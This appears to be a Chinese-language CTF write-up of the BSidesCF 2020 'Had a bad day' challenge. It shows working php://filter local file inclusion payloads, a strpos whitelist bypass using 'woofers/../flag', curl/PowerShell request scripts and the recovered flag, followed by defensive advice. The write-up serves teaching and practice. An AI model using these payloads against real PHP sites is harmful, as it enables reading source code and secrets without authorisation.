---
title: "【web】 BSidesCF2020-Had a bad day php filter 伪协议读源码"
date: 2026-12-29 14:00:00
tags:
  - CTF
  - 文件包含
  - php://filter
  - 伪协议
  - LFI
categories: buuctf-CTF-web
---

# [BSidesCF 2020] Had a bad day — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | BSidesCF 2020 |
| 题目名称 | Had a bad day |
| 分类 | WEB / PHP / 伪协议、WEB / PHP / 文件包含 |
| 难度 | 简单（1 分，1226 人解出） |
| 考点 | LFI 文件包含 → `php://filter` 伪协议读源码（绕过"执行不显示"）→ `strpos` 子串白名单绕过 → 后缀拼接借力打力 |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com/`（动态，带倒计时） |
| 工具 | 浏览器 / curl（cmd） |

## 二、考点判断

首页是一个"选猫选狗治愈你"的按钮页，两个按钮 value 分别是 `woofers` / `meowers`，以 GET 提交到 index.php：

```html
<form action="index.php" method="get" id="choice">
  <button ... name="category" value="woofers">Woofers</button>
  <button ... name="category" value="meowers">Meowers</button>
</form>
```

按钮点了以后页面"内容区"换了内容（动物图片）——这强烈暗示后端在**根据 category 的值插入/渲染某个本地文件**，典型 LFI 面。

先做三发探测：

| 请求 | 回显 | 结论 |
|---|---|---|
| `?category=woofers` | 动物图片（正常加载） | 存在按参数加载文件的逻辑 |
| `?category=meowers` | 动物图片 | 同上 |
| `?category=php://filter/convert.base64-encode/resource=flag` | `Sorry, we currently only support woofers and meowers.` | 参数被**某种白名单**拦了，但这条 Sorry 消息就是白名单提示本身 |

被拦说明有检查，但检查挡得住"值不等于 woofers/meowers"，挡不含子串的变体。下一步读 index.php 源码看检查逻辑——**用 filter 读自身**。

## 三、源码获取（本题第一层绕过）

`index.php?category=` 的检查里居然允许 `index`——于是读 index.php 自身源码：

```
GET /index.php?category=php://filter/convert.base64-encode/resource=index
```

回显一坨 base64（嵌在 `page-include` div 里），本地解码：

```powershell
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<粘贴那串>'))
```

拿到核心源码：

```php
<div class="page-include">
    <?php
        $file = $_GET['category'];

        if(isset($file))
        {
            if( strpos( $file, "woofers" ) !==  false || strpos( $file, "meowers" ) !==  false || strpos( $file, "index" ) != false){
                include ($file . '.php');
            }
            else{
                echo "Sorry, we currently only support woofers and meowers.";
            }
        }
    ?>
</div>
```

白盒后三个关键结论：

1. **`strpos` 是子串白名单**——参数里任何位置含 `woofers`/`meowers`/`index` 即放行，不是相等比较；
2. **include 拼了 `.php` 后缀**——传 `flag` 实际打开 `flag.php`，后缀拼接不构成障碍反成捷径；
3. 直接 `resource=flag` 被拦（`flag` 里没有那三个子串），**要绕的只是 strpos 这一层**。

## 四、攻击流程（简明六步）

```
① 探测: 两个按钮值 woofers/meowers → GET 提交 → 疑似按参数加载本地文件(LFI 面)
② 读源码(借力打力): ?category=php://filter/convert.base64-encode/resource=index
   (白名单自己含 "index", 读自身零成本)
③ 白盒: strpos 子串白名单 + include($file.'.php') 后缀拼接
④ 构造: php://filter/convert.base64-encode/resource=woofers/../flag
        └── 垫子: woofers 过 strpos ──┘└ ../ 回跳目录 ──┘└ 目标 flag(+自动拼.php)
⑤ 请求: 回显 base64
⑥ 解码: flag 在 flag.php 源码注释里
```

一图流版本：

```
?category=php://filter/convert.base64-encode/resource=index      ← 先读源码
?category=php://filter/convert.base64-encode/resource=woofers/../flag  ← 再读 flag.php
→ base64 解码 → CTF2{...}
```

## 五、

### 第 1 发：读 index.php 自身

```
GET /index.php?category=php://filter/convert.base64-encode/resource=index

回显(page-include 区): PGh0bWw+CiAgPGhlYWQ+...（约1KB base64）
```

解码即上节源码。

### 第 2 发：直接读 flag 被拦（对照组，证明绕过必要）

```
GET /index.php?category=php://filter/convert.base64-encode/resource=flag
回显: Sorry, we currently only support woofers and meowers.
```

`flag` 不含 woofers/meowers/index 任何子串 → 被白名单拦截。**这一发不是浪费，是证明"必须绕"的证据**。

### 第 3 发：只塞垫子不带跳转（对照组，看路径拼接规律）

```
GET /index.php?category=woofers/../flag
回显: <!-- Can you read this flag? -->      ← PHP 执行了 flag.php, 但只吐出了 HTML 注释部分!
```

这发最有教学价值：include 把 flag.php **当 PHP 执行**了——`<!-- Can you read this flag? -->` 是它在 PHP 标签外的输出。但 `<?php ... ?>` 里的内容（藏着 flag）被执行而非显示，**flag 被吃掉了**。这就是"直接包含 .php 不行"的根本原因，也是 filter 存在的意义。

### 第 4 发：filter + 垫子 + 回跳（最终 payload）

```
GET /index.php?category=php://filter/convert.base64-encode/resource=woofers/../flag

回显(page-include 区): PCEtLSBDYW4geW91IHJlYWQgdGhpcyBmbGFnPyAtLT4KPD9waHAKIC8vIENURjJ7...
```

base64 解码：

```php
<!-- Can you read this flag? -->
<?php
 // CTF2{1cf62b6b-184f-40b1-88f1-89a82d70fd7f}
?>
```

flag 到手。

### payload 的一句话拆解

```
php://filter/convert.base64-encode/resource=woofers/../flag
└──────────┬──────────┘└────────┬────────┘└────┬───────────┘
     filter 伪协议头         base64 过滤器     resource 指向目标文件
                                          ├── woofers  ← 过 strpos 检查的垫子
                                          ├── /../     ← 路径回跳(抵消 woofers 目录)
                                          └── flag     ← 拼上 .php 后 = flag.php
```

一个参数同时干了四件事：过白名单 / 声明过滤器 / 回跳目录 / 落在目标文件。

## 六、完整直通命令

```powershell
$b = 'https://yryevo2bh4ibnfsuoerr52wgfq.env.ctf2.wetolink.com'

# 1.读 index.php 源码(可选,已在本文贴出)
$r = (& curl.exe -s "$b/index.php?category=php://filter/convert.base64-encode/resource=index") -join ''
[regex]::Match($r, 'page-include">\s*([A-Za-z0-9+/=]+)').Groups[1].Value

# 2.读 flag.php
$r = (& curl.exe -s "$b/index.php?category=php://filter/convert.base64-encode/resource=woofers/../flag") -join ''
$b64 = [regex]::Match($r, 'page-include">\s*([A-Za-z0-9+/=]+)').Groups[1].Value
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b64))
```

浏览器流：地址栏直接贴 `?category=php://filter/convert.base64-encode/resource=woofers/../flag`，肉眼看到 base64 后复制进在线工具/PowerShell 解码即可。

判读表：

| 回显 | 含义 | 处理 |
|---|---|---|
| `Sorry, we currently only support...` | 撞 strpos 白名单 | 参数里塞 `woofers/../` 子串垫子 |
| `Warning: include(...): failed to open stream` | 拼接出的路径不存在 | 看错误里的完整路径（如 `flag.php.php`），去掉多余后缀 |
| `<!-- Can you read this flag? -->`（仅注释无 flag） | include 把它当 PHP **执行**了 | 换 `php://filter` 读源码 |
| 一坨 base64 | 成功 | 解码 |

## 七、踩坑/对照记录

| 现象 | 原因 | 解决 |
|---|---|---|
| `resource=flag` 直接被拒 | "flag" 不含三个白名单子串 | 塞垫子：`resource=woofers/../flag` |
| 试过 `resource=./flag` 仍被拒 | `./flag` 一样不含子串 | 同上，问题不在路径 |
| `woofers/../flag.php` 报 No such file：`flag.php.php` | 手写了 `.php` 后缀，include 又拼一次 | **不要手写后缀**，让 include 自己拼 |
| 直接 `woofers/../flag` 只见注释不见 flag | include 执行了 flag.php，PHP 代码段被吃 | 必须 filter 编码读源码，不能直接包含 |
| 在 filter 参数链塞 woofers（`.../woofers/resource=...`）也想试 | 语法上也可行（filter 忽略未知段） | 两条路都通，`resource` 路径里塞更直观 |

## 八、知识点总结

### 1. `php://filter` —— LFI 读源码的标准姿势

对 include/file_get_contents，**直接包含 .php 文件会执行它**（本题第 3 发实证：只吐出 PHP 标签外的 HTML 注释，`<?php ?>` 内的 flag 被执行消失）。filter 伪协议让 PHP 把文件内容**当数据流过 base64 编码**，include 变成"输出编码后的源码"。

常用形态：

```
php://filter/convert.base64-encode/resource=<目标>
php://filter/read=convert.base64-encode/resource=<目标>   # read= 与省略等价
php://filter/read=string.rot13/resource=<目标>            # 无解码工具时的变体
php://filter/convert.iconv.UTF-8.UTF-7/resource=<目标>    # iconv 变体, 过某些 WAF
```

**读源码场景**优先 base64：无乱码、本地一行解码、嵌在 HTML 里也好抠。

### 2. `strpos` 白名单 = 把子串当权限凭证

```php
strpos($file, "woofers") !== false   // "xxxwoofersxxx" 也过
```

权限/白名单判断用"字符串包含"是设计失误：子串可以在参数的**任何位置**（目录名、filter 参数链、query 参数、路径段），检查者永远枚举不完。同族漏洞：HTTP 头检查（Referer 含某字符串即放行）、URL 域名后缀检查（`endswith(".example.com")` 写成 `contains`）。**正确姿势：`in_array($file, ['woofers','meowers'], true)` 严格全等白名单，或干脆用映射表。**

### 3. 后缀拼接的三种破法

| 破法 | 写法 | 适用条件 |
|---|---|---|
| **目录回跳** | `垫子/../` | 目标文件本来就带 `.php` 后缀——让拼接自然落位（**本题**） |
| query 截断 | `target.php?a=xxx` | 远程包含流/URL 参数被拼在路径里 |
| 空字节截断 | `target%00` | 仅 PHP < 5.3.4 |

本题的巧妙处：`.php` 后缀不是障碍——传 `flag` 自动拼成 `flag.php`，**真正要绕的只有 strpos**。先读源码再决定"绕什么"，比上来就试 payload 高效得多。

### 4. 方法论沉淀：LFI 题的固定三板斧

1. **读自身源码**：`php://filter/...resource=index`（本题白名单含 "index" 零成本；不含时试 `resource=index.php`、`resource=./index` 等）
2. **白盒后设计绕过**：看清检查语义（子串/全等/长度/黑名单）与拼接行为（后缀/前缀/无）
3. **对照实验留证**：每一个"失败回显"都记录（Sorry / Warning 路径错误 / 只见注释）——它们分别证明了白名单存在、拼接规律、执行不显示三个事实，比直接跳到成功 payload 更有复盘价值

### 5. 防御视角

- include 的参数永远不接用户输入；必须动态包含时用**全等白名单映射**（`$map['woofers'] = 'woofers.php'`），用户只能选键不能传路径
- 关闭 `allow_url_include`（本题虽未涉远程，但 LFI+RFI 常成对出现）
- 敏感文件（flag.php/config）不放 Web 根，session/上传目录与包含目录隔离
- error reporting 线上关闭——`failed to open stream: ... in /var/www/html` 直接把绝对路径送给了攻击者（本题 Warning 泄了 `/var/www/html`）

## 九、Flag

```
CTF2{1cf62b6b-184f-40b1-88f1-89a82d70fd7f}
```

---

## 附录 A：完整请求/回显对照

| # | 请求 | 回显特征 | 证明了什么 |
|---|---|---|---|
| 1 | `?category=woofers` | 动物图片 | 参数驱动文件加载（LFI 面） |
| 2 | `?category=php://filter/.../resource=index` | base64 → index.php 源码 | filter 可用、白名单含 index |
| 3 | `?category=php://filter/.../resource=flag` | `Sorry...` | 直接路径被 strpos 拦 |
| 4 | `?category=woofers/../flag` | 只有 HTML 注释 | 垫子绕过成功；但 include **执行**了源码，flag 被吃 |
| 5 | `?category=php://filter/.../resource=woofers/../flag` | base64 → flag.php 源码 | 最终解：含 flag |

